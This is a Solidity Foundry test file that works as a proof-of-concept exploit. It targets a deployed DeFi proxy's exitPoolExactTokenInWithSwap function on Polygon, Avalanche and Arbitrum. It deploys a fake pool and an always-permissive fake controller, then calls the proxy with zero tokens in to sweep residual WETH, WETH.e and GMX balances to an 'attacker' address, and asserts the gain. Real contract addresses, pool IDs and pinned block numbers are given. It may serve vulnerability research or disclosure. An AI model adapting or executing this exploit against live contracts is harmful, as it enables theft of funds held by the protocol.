// SPDX-License-Identifier: MIT
pragma solidity ^0.8.26;

import "forge-std/Test.sol";

interface IERC20T {
    function balanceOf(address) external view returns (uint256);
}

interface IVaultT {
    struct ExitPoolRequest {
        address[] assets;
        uint256[] minAmountsOut;
        bytes userData;
        bool toInternalBalance;
    }
    function getPoolTokens(bytes32) external view returns (address[] memory, uint256[] memory, uint256);
}

interface IProxyInvestT {
    struct ExitPoolRequest {
        address[] assets;
        uint256[] minAmountsOut;
        bytes userData;
        bool toInternalBalance;
    }
    function exitPoolExactTokenInWithSwap(
        address recipient, address controller, uint256 amountBptIn, address tokenOut,
        uint256 minAmountOut, ExitPoolRequest calldata request, bytes[] calldata datas
    ) external returns (uint256 amountOut);
}

contract FakePoolT {
    bytes32 public immutable poolId;
    constructor(bytes32 p) { poolId = p; }
    function getPoolId() external view returns (bytes32) { return poolId; }
    function transferFrom(address, address, uint256) external pure returns (bool) { return true; }
}

contract FakeControllerT {
    address public immutable poolAddr;
    constructor(address p) { poolAddr = p; }
    function pool() external view returns (address) { return poolAddr; }
    function isAllowedAddress(address) external pure returns (bool) { return true; }
    function getManager() external pure returns (address) { return address(0xBEEF); }
    function getJoinFees() external pure returns (uint64, uint64) { return (0, 0); }
}

contract Ex103ForkTest is Test {
    address constant VAULT = 0xBA12222222228d8Ba445958a75a0704d566BF2C8;
    address attacker = address(0xBEEF);

    function _request(bytes32 poolId) internal view returns (IVaultT.ExitPoolRequest memory req) {
        (address[] memory tokens,,) = IVaultT(VAULT).getPoolTokens(poolId);
        req.assets = tokens;
        req.minAmountsOut = new uint256[](tokens.length);
        req.userData = abi.encode(uint256(1), uint256(0));
        req.toInternalBalance = false;
    }

    function _fork(string memory rpcEnv, uint256 defaultPin, string memory defaultRpc) internal {
        string memory url = vm.envOr(rpcEnv, defaultRpc);
        uint256 pin = vm.envOr(string.concat(rpcEnv, "_PIN"), defaultPin);
        if (pin == 0) vm.createSelectFork(url);
        else vm.createSelectFork(url, pin);
    }

    function _sweep(string memory rpcEnv, uint256 defaultPin, string memory defaultRpc, address proxy, bytes32 poolId, address tokenOut) internal {
        _fork(rpcEnv, defaultPin, defaultRpc);
        uint256 pin = block.number;
        FakePoolT fp = new FakePoolT(poolId);
        FakeControllerT fc = new FakeControllerT(address(fp));
        uint256 before = IERC20T(tokenOut).balanceOf(proxy);
        require(before > 0, "no residual");
        IVaultT.ExitPoolRequest memory req = _request(poolId);
        bytes[] memory datas = new bytes[](req.assets.length - 1);
        for (uint i = 0; i < datas.length; i++) datas[i] = hex"d2c4b598";
        uint256 g = gasleft();
        vm.prank(attacker);
        IProxyInvestT(proxy).exitPoolExactTokenInWithSwap(
            attacker, address(fc), 0, tokenOut, 0, IProxyInvestT.ExitPoolRequest({
                assets: req.assets, minAmountsOut: req.minAmountsOut, userData: req.userData, toInternalBalance: false
            }), datas
        );
        uint256 gasUsed = g - gasleft();
        assertEq(IERC20T(tokenOut).balanceOf(proxy), 0, "residual not swept");
        assertEq(IERC20T(tokenOut).balanceOf(attacker), before, "attacker gain mismatch");
        console2.log("pin", pin);
        console2.log("proxy", proxy);
        console2.log("token", tokenOut);
        console2.log("swept units", before);
        console2.log("gas used", gasUsed);
    }

    function test_polygon_WETH_fresh_pin() public {
        _sweep("POLYGON_RPC", 99625016, "https://polygon.drpc.org", 0x77F18A3963796Dd252EbEF15C9eadfE229c7c89a,
            0xfaf3bc722d34146be83a2aac40b43148a51a9126000200000000000000000b4c,
            0x7ceB23fD6bC0adD59E62ac25578270cFf1b9f619);
    }

    function test_avalanche_WETHe_fresh_pin() public {
        _sweep("AVALANCHE_RPC", 104003900, "https://api.avax.network/ext/bc/C/rpc", 0xaE107b47f1565b8EF0c537E4322866d42095051a,
            0x856561c3b21efca7e483b1ad197e4ab5fb56ccdb000100000000000000000048,
            0x49D5c2BdFfac6CE2BFdB6640F4F80f226bc10bAB);
    }

    function test_arbitrum_GMX_fresh_pin() public {
        _sweep("ARBITRUM_RPC", 536384515, "https://arb1.arbitrum.io/rpc", 0x77F18A3963796Dd252EbEF15C9eadfE229c7c89a,
            0x2ae2baeec8ccd16075d821832ffee9172bae36760001000000000000000004f1,
            0xfc5A1A6EB076a2C7aD06eD22C90d7E710E35ad0a);
    }

    function test_negative_control_minOut_reverts() public {
        _fork("POLYGON_RPC", 99625016, "https://polygon.drpc.org");
        bytes32 poolId = 0xfaf3bc722d34146be83a2aac40b43148a51a9126000200000000000000000b4c;
        FakePoolT fp = new FakePoolT(poolId);
        FakeControllerT fc = new FakeControllerT(address(fp));
        IVaultT.ExitPoolRequest memory req = _request(poolId);
        bytes[] memory datas = new bytes[](req.assets.length - 1);
        for (uint i = 0; i < datas.length; i++) datas[i] = hex"d2c4b598";
        vm.prank(attacker);
        vm.expectRevert();
        IProxyInvestT(0x77F18A3963796Dd252EbEF15C9eadfE229c7c89a).exitPoolExactTokenInWithSwap(
            attacker, address(fc), 0, 0x7ceB23fD6bC0adD59E62ac25578270cFf1b9f619, type(uint256).max,
            IProxyInvestT.ExitPoolRequest({
                assets: req.assets, minAmountsOut: req.minAmountsOut, userData: req.userData, toInternalBalance: false
            }), datas
        );
    }
}
